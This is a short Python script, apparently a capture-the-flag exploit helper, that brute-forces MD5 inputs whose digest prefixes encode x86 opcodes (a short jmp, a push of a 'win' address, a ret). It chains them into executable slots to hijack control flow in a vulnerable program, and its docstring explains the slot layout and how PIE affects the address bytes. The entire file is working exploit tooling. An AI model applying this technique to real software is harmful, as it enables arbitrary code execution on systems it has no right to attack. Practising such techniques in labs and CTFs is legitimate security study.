"""Plan a jump-to-win chain out of hash-generated instruction slots.

Layout idea: the program writes digest[:4] of each input into consecutive
4-byte slots, then jumps to slot 0. Only the first bytes of each digest
are under your control, so make each slot do one small thing:
    slot0: EB 02 ?? ??          jmp over the 2 junk bytes
    slot1: 68 <win[0:3]> ...    push imm32 (needs 4 chosen bytes, heavy)
    slot2: ?? C3                any 1-byte-harmless op, then ret
Pass the slot patterns and this finds inputs for the cheap ones; for the
4-byte push, precompute a table offline or pick a different gadget when
the win address bytes are partly known in advance (PIE keeps low 12 bits).
"""
import hashlib
import itertools
import struct


def find(pattern, fmt=str):
    for n in itertools.count():
        d = hashlib.md5(fmt(n).encode()).digest()
        if all(p is None or d[i] == p for i, p in enumerate(pattern)):
            return fmt(n)


def plan(win_addr, push_bytes_known=2):
    """Returns inputs for each slot; the push slot only matches the first
    `push_bytes_known` address bytes, so set it to 4 for a real run."""
    addr = struct.pack("<I", win_addr)
    jmp = find([0xEB, 0x02])
    push = find([0x68] + list(addr[:push_bytes_known]))
    ret = find([None, 0xC3])
    return {"jmp": jmp, "push": push, "ret": ret}


if __name__ == "__main__":
    print(plan(0x5655625D))
